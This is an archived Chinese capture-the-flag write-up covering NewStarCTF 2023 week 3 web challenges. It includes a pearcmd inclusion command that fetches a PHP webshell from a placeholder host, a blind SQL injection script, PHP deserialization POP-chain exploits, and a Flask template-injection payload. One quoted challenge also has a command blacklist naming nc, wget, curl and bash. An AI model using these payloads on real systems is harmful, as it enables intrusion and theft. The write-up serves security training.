---
title: NewStarCTF 2023-WEEK3 Web WriteUp
author: lazy_forever
blog_name: lazy_forever's Blog
blog_url: https://blog.lazyforever.top/
source_url: https://blog.lazyforever.top/2023/10/17/2023newstarctfweek3
published_at: '2023-10-17'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- web
summary: 解题 5/6 Include 🍐打开容器，提示phpinfo 进入phpinfo.php查看php配置，发现register_argc_argv配置被打开，index.php内部有一个后缀名为.php的文件包含，通过pearcmd来包含进行恶意文件的下载，在vps上构造恶意文件
  12<?php echo '<?php...
license: 版权归原作者所有
content_hash: sha256:5c6f34ac5e90a4e8776b8e7e573031d47194e292069db33c00de5cae06813d60
---

> **原文标题**：NewStarCTF 2023-WEEK3 Web WriteUp
> **作者 / 博客**：lazy_forever（[lazy_forever's Blog](https://blog.lazyforever.top/)）
> **原文链接**：<https://blog.lazyforever.top/2023/10/17/2023newstarctfweek3>
> **发布日期**：2023-10-17 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

解题 5/6

## Include 🍐

打开容器，提示phpinfo

进入phpinfo.php查看php配置，发现register_argc_argv配置被打开，index.php内部有一个后缀名为.php的文件包含，通过pearcmd来包含进行恶意文件的下载，在vps上构造恶意文件

```php
<?php
echo '<?php system($_GET[0]);';
```

使用pearcmd包含：`?f=pearcmd&+install+-R+/var/www/html+http://ip:port/evil.php`

进入tmp/pear/download/evil.php直接命令执行即可。

## medium_sql

跟Week2差不多，但是把union的大小写禁用了，用不了联合注入，使用布尔注入

贴个布尔注入脚本

```python
import requests
import string

url='http://4bbc4bf0-4b86-4dc7-90db-8609acab2c76.node4.buuoj.cn:81/?id=TMP0919\'And if(suBstring((seLect flag from ctf.here_is_flag liMit%201),{},1)=\'{}\',1,0)--+'

all_chars = string.ascii_lowercase + string.digits + "_"+"{"+"}"+"-"

flag=''

for i in range(1,50):
    for j in all_chars:
        ppp=url.format(i, j)
        re=requests.get(ppp)
        if len(re.text)>450:
            print(j,end='')
            break

print("Flag: ", flag)
```

## POP Gadget

打开容器，是php反序列化

POP链：`Begin->name->__destruct()->Then->func->__toString()->Super->obj->invoke()->Handle->obj->__call->CTF->handle->end()->WhiteGod->__unset()`

payload：

```php
<?php
highlight_file(__FILE__);

class Begin
{
    public $name;

    public function __destruct()
    {
        if (preg_match("/[a-zA-Z0-9]/", $this->name)) {
            echo "Hello";
        } else {
            echo "Welcome to NewStarCTF 2023!";
        }
    }
}

class Then
{
    private $func;

    public function __construct()
    {
        $this->func = new Super;
    }

    public function __toString()
    {
        ($this->func)();
        return "Good Job!";
    }

}

class Handle
{
    protected $obj;

    public function __construct()
    {
        $this->obj = new CTF;
    }

    public function __call($func, $vars)
    {
        $this->obj->end();
    }

}

class Super
{
    protected $obj;

    public function __construct()
    {
        $this->obj = new Handle;
    }
    public function __invoke()
    {
        $this->obj->getStr();
    }

    public function end()
    {
        die("==GAME OVER==");
    }
}

class CTF
{
    public $handle;
    public function __construct()
    {
        $this->handle = new WhiteGod;
    }

    public function end()
    {
        unset($this->handle->log);
    }

}

class WhiteGod
{
    public $func = 'system';
    public $var = 'cat /flag';

    public function __unset($var)
    {
        ($this->func)($this->var);
    }
}

$a = new Begin;
$a->name = new Then;
echo urlencode(serialize($a));
```

## GenShin

打开容器后发现返回表头pop值为/secr3tofpop

进入后发现是python flask的ssti

黑名单有`{{}}`，`os`，`=`等

`name={%print({}.__class__.__bases__[0].__subclasses__())%}`查看所有方法

使用FileLoader

`?name={%print({}.__class__.__bases__[0].__subclasses__()[99][%22get_data%22](0,%22flag%22))%}`

得到flag

## R!!!C!!!E!!!

打开容器，发现代码：

```php
<?php
highlight_file(__FILE__);
class minipop{
    public $code;
    public $qwejaskdjnlka;
    public function __toString()
    {
        if(!preg_match('/\\$|\.|\!|\@|\#|\%|\^|\&|\*|\?|\{|\}|\>|\<|nc|tee|wget|exec|bash|sh|netcat|grep|base64|rev|curl|wget|gcc|php|python|pingtouch|mv|mkdir|cp/i', $this->code)){
            exec($this->code);
        }
        return "alright";
    }
    public function __destruct()
    {
        echo $this->qwejaskdjnlka;
    }
}
if(isset($_POST['payload'])){
    //wanna try?
    unserialize($_POST['payload']);
}
```

过滤的字符有点多，不太容易RCE，最后用了个小技巧，把index.php中的`|`删去，然后再命令执行。

给出payload：

```php
<?php
highlight_file(__FILE__);
class minipop
{
    public $code;
    public $qwejaskdjnlka;
    public function __toString()
    {
        if (!preg_match('/\\$|\.|\!|\@|\#|\%|\^|\&|\*|\?|\{|\}|\>|\<|nc|tee|wget|exec|bash|sh|netcat|grep|base64|rev|curl|wget|gcc|php|python|pingtouch|mv|mkdir|cp/i', $this->code)) {
            exec($this->code);
        }
        return "alright";
    }
    public function __destruct()
    {
        echo $this->qwejaskdjnlka;
    }
}
$a = new minipop;
$a->qwejaskdjnlka = new minipop;
$a->qwejaskdjnlka->code = 'sed -i \'s/|//g\' index`echo -e "\x2ep"`hp';
$a->qwejaskdjnlka->code = 'ls / >1.php';
$a->qwejaskdjnlka->code = 'cat /flag_is_h3eeere >1.php';
echo (serialize($a));
```

## OtenkiGirl

不会，等个官方wp，但凭感觉是原型链污染

## 总结

第三周感觉难度上来了，做起来有点费劲了

贴个官方wp：<https://shimo.im/docs/QPMRxzGktzsZnzhz>
